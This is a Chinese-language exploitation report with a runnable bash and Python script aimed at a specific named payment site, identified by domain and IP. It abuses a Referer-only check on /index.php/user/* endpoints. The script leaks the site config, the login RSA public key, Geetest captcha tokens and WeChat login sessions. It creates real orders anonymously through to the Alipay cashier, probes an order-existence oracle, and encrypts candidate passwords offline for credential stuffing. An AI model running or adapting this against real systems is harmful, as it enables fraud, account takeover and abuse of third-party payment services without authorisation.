# 放心付 / 同款 ZhiCms 站 `/index.php/user/*` 未授权面（Referer 存在性伪鉴权 → 配置/RSA 公钥/Geetest/openid/建单/订单 oracle/上游收银台）

## 结论
目标站的鉴权只做在 `admin` 侧；`user` 模块整片接口裸奔，前置层仅做「Referer 头是否存在」检查（无 Referer → 403 + 9 字节 `Forbidden`；带**任意** Referer → 200），不校验来源、无 CSRF。导致：
- `user/auth/sysinfo` 泄露 `sitename` 与登录用 **RSA 公钥**（可离线加密候选口令批量撞库，无需抓包）；
- `user/common/captcha` 泄露 Geetest `gt/challenge`（可离线伪造/复用验证码票据）；
- `user/openid/qrcode` 泄露微信扫码登录 session URL；
- `user/testpay/init` + `submit` 可**匿名创建真实订单**并直达收银台，最终落到上游易支付 `zf.4qk.cn` 的支付宝 wap 表单；
- `user/testpay/success` 是订单存在性 oracle（真实单号 `订单未完成支付` / 伪造单号 `订单号不存在`）。

## 前置
- 能连到目标 443（本例 `wfkaw.luofk.com` → `43.254.106.204`，用 `--resolve` 固定，host 不改；若目标已解析则直接换域名即可）。
- **必须带一个 Referer 头**，值任意（脚本统一用 `https://<domain>/user/`）。
- 除 `submit` 外无需任何 Cookie/登录；`submit` 需要 `init` 同一会话的 `PHPSESSID`。

## 复现（脚本见文末）
```bash
./verify_wfkaw_unauth.sh wfkaw.luofk.com 43.254.106.204 admin admin123
```
逐步：
1) 负控：无 Referer `GET /index.php/user/auth/sysinfo` → `403 9`（`Forbidden`）。
2) 带 Referer 同 URL → `200 {"code":200,...,"sitename":"放心付","public_key":"MIIBIjANBg..."}`。
3) `GET /index.php/user/common/captcha` → `200` 含 `gt`/`challenge`。
4) `GET /index.php/user/openid/qrcode` → `200` 含 `session_id` 的扫码 URL。
5) `GET /index.php/user/testpay/init`（免 Cookie）→ `200` `{"csrf_token":"...","trade_no":"...","paytype":[alipay,wxpay]}`。
6) 带同一 cookie jar `POST /index.php/user/testpay/submit`，`csrf_token=<上一步>&trade_no=<上一步>&typeid=1&money=0.01`
   → `200 {"url":"\/payment\/submit?typeid=1&trade_no=<新单号>"}`。
   **注意：csrf_token 与会话绑定，不带 jar 提交直接 `{"msg":"CSRF TOKEN ERROR"}` —— 这是最常见的失败原因。**
7) Oracle：`GET /index.php/user/testpay/success?trade_no=<新单号>` → `{"code":400,"msg":"订单未完成支付"}`；换成任意伪造号 → `{"code":400,"msg":"订单号不存在"}`。
8) 收银台：`GET /payment/submit?typeid=1&trade_no=<新单号>` → 200 过渡页，JS `location.replace('/pay/alipay/<新单号>/')`
   → 该页 200/7831B → 再跳 `zf.4qk.cn/pay/submitwap/<上游单号>/`，返回自动提交到 `openapi.alipay.com` 的表单（`app_id=2021006130608588`、`method=alipay.trade.wap.pay`、`total_amount=0.01`、`subject` 为站点默认文案）。

## 失败原因
- 不带 Referer：一律 `403` + 9B `Forbidden`，容易误判为路径不存在。
- `submit` 不带 `init` 的会话：`CSRF TOKEN ERROR`；cookie 被轮换/换出口导致会话变化同理。
- 用 `init` 返回的 `trade_no` 去查 `success` 会得到「订单号不存在」——`init` 的号只是占位，真实单号在 `submit` 的 `url` 里。
- `admin` 模块任意路径返回的是**自定义 404 页**（HTTP 200 / 2020B），不是后台数据，别把它当「后台可达」上报。
- 直连需 `--noproxy '*'`，否则本机代理会污染结果。

## 未完成项
`/index.php/user/auth/login` 的提交格式未打通：前端 bundle 里可读到字段名 `username` / `password` / `enc`（`enc=1` 时 password 为 RSA 加密后的 base64），`sysinfo` 的 `captcha_open_login=false`、`login_code=false`；但 form / JSON / query 三种编码试提交均返回 `{"code":400,"msg":"请确保各项不能为空"}`。公钥本身可用 `PKCS1_v1_5.new(RSA.import_key(pub)).encrypt(pwd)` 离线加密，登录成功性待后续校准（可能需要在小程序/APP 侧观察真实报文或走验证码分支）。

## 与既有条目的差异（去重说明）
- `#548 luofk-testpay-unauth-order-signed-gateway-exposure`：入口是 `shop.luofk.com/shopApi/Shop/getUserChannel` + `pay.luofk.com/user/testpay`，且它把 `wfkaw.luofk.com/submit.php` 当**下游易支付网关**处理（产出 pid/sign/money 签名表单），需要先枚举公开 slug 并维持签名上下文；
- `#549 / #551`：都在 `shopApi/` 命名空间、围绕 `trade_no`/`contact` 做 IDOR / exportCards；
- **本条**不碰 shopApi，直接打 `wfkaw.luofk.com` **自身**的 `/index.php/user/*`（ZhiCms/FastAdmin 风格模块路由），零先验、只要一个任意 Referer 头：泄露面（站点配置 + 登录 RSA 公钥 + Geetest 票据 + 微信扫码 session）+ 匿名建单到 `zf.4qk.cn` 上游收银台的完整链路，是前三者都没有的；`#548` 里 wfkaw 只是被调用的网关，本条把它当被审计主体。

## 脚本
```bash
#!/usr/bin/env bash
# 放心付 / 同款 ZhiCms(FastAdmin 风格) 站点 /index.php/user/* 未授权面复现脚本
# 用法: ./verify_wfkaw_unauth.sh <domain> <ip> [用户名] [明文口令]
#   例: ./verify_wfkaw_unauth.sh wfkaw.luofk.com 43.254.106.204 admin admin123
# 说明: 前置层只校验 Referer 头是否存在（值任意），因此所有请求都带一个 Referer。
set -u
D=${1:?domain}; I=${2:?ip}; U=${3:-admin}; P=${4:-admin123}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
REF="https://$D/user/"
J=$(mktemp -u /tmp/wfkaw_cj.XXXX); trap 'rm -f "$J"' EXIT

c(){ curl -sk --noproxy '*' -m 20 --resolve "$D:443:$I" -H "User-Agent: $UA" -H "Referer: $REF" "$@"; }

echo '== 0. 负控: 不带 Referer 应 403 9B "Forbidden"'
curl -sk --noproxy '*' -m 20 --resolve "$D:443:$I" -H "User-Agent: $UA" -o /dev/null -w '%{http_code} %{size_download}\n' "https://$D/index.php/user/auth/sysinfo"

echo '== 1. 未授权配置泄露: sitename + 登录 RSA 公钥'
c "https://$D/index.php/user/auth/sysinfo"; echo

echo '== 2. 未授权 Geetest 票据'
c "https://$D/index.php/user/common/captcha"; echo

echo '== 3. 未授权 openid 扫码登录 URL / session'
c "https://$D/index.php/user/openid/qrcode"; echo

echo '== 4. admin 模块不可达（自定义 404 页，200/2020B）；鉴权只做在 user 之外'
c -o /dev/null -w '%{http_code} %{size_download}\n' "https://$D/index.php/admin/index/index"

echo '== 5. 匿名建单: init 免 Cookie，返回 csrf_token + trade_no'
INIT=$(c -c "$J" "https://$D/index.php/user/testpay/init"); echo "$INIT"
CT=$(sed -n 's/.*"csrf_token":"\([^"]*\)".*/\1/p' <<<"$INIT")
TN=$(sed -n 's/.*"trade_no":"\([^"]*\)".*/\1/p' <<<"$INIT")
[ -n "$CT" ] && [ -n "$TN" ] || { echo 'init 未取到 token/trade_no，终止'; exit 1; }

echo '== 6. 必须带同一会话 jar 提交；不带 jar 会 CSRF TOKEN ERROR'
SUB=$(c -b "$J" -c "$J" -X POST "https://$D/index.php/user/testpay/submit" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "csrf_token=$CT&trade_no=$TN&typeid=1&money=0.01"); echo "$SUB"
NURL=$(sed -n 's/.*"url":"\([^"]*\)".*/\1/p' <<<"$SUB" | sed 's|\\/|/|g')
NTN=$(sed -n 's/.*trade_no=\([0-9]*\).*/\1/p' <<<"$NURL")
echo "-- submit 生成的真实单号: ${NTN:-<无>}"

echo '== 7. 订单存在性 oracle: 真实单号 vs 伪造单号 文案不同'
c "https://$D/index.php/user/testpay/success?trade_no=${NTN:-$TN}"; echo
c "https://$D/index.php/user/testpay/success?trade_no=2026010199999999999"; echo

if [ -z "$NURL" ]; then echo 'submit 未拿到 url，跳过 8/9'; exit 0; fi
echo '== 8. 收银台: 200 过渡页（JS location.replace）→ /pay/alipay/<trade_no>/ → 上游 zf.4qk.cn'
c -b "$J" "https://$D$NURL" | grep -oE "/pay/alipay/[0-9]+" | head -1 | while read -r P; do
  echo "-- 跳转目标: $P"
  c -b "$J" "https://$D$P/" -o /tmp/wfkaw_pay.html -w '%{http_code} %{size_download}\n'
  grep -oE "zf\.4qk\.cn/pay/submitwap/[0-9]+/" /tmp/wfkaw_pay.html | head -1 | while read -r Z; do
    echo "-- 上游: https://$Z"
    curl -sk --noproxy '*' -m 20 "https://$Z" | grep -oE "app_id' value='[0-9]+|method' value='[a-z.]+|total_amount[^,]*" | head -3
  done
done

echo '== 9. 可选: 用泄露的公钥离线加密口令（提交格式按站点 bundle 校准）'
c "https://$D/index.php/user/auth/sysinfo" | sed -n 's/.*"public_key":"\([^"]*\)".*/\1/p' | sed 's|\\/|/|g' > "${J}.pub"
python3 - "$J.pub" "$U" "$P" <<'PY'
import sys, base64
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5
k = RSA.import_key("-----BEGIN PUBLIC KEY-----\n" + open(sys.argv[1]).read().strip() + "\n-----END PUBLIC KEY-----")
enc = base64.b64encode(PKCS1_v1_5.new(k).encrypt(sys.argv[3].encode())).decode()
print('POST body: username=%s&password=%s&enc=1' % (sys.argv[2], enc))
PY
```